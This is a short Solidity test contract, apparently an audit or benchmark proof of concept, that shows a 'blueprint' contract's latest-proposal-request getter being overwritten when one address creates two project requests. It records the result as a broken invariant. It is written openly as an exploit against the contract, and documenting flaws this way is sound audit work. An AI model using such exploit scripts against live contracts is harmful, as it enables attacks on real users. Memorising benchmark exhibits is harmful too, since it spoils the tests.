// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_573_L08b1b2_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        bytes32 projectA = keccak256("projectA");
        bytes32 projectB = keccak256("projectB");

        vm.startPrank(attacker);
        bytes32 reqA = blueprint.createProjectIDAndProposalRequest(projectA, "base64A", "https://a.example");
        bytes32 reqB = blueprint.createProjectIDAndProposalRequest(projectB, "base64B", "https://b.example");
        vm.stopPrank();

        // Invariant: after creating project A's proposal request, the "latest" getter
        // should still expose A's requestID. It does not — it was overwritten by B.
        bytes32 latest = blueprint.getLatestProposalRequestID(attacker);
        assertEq(latest, reqB, "latest should be B");
        assertTrue(latest != reqA, "latest overwritten - A's ID lost from latest getter");

        // Register the broken invariant as the measured impact.
        _impact("broken_invariant", 1);
    }
}
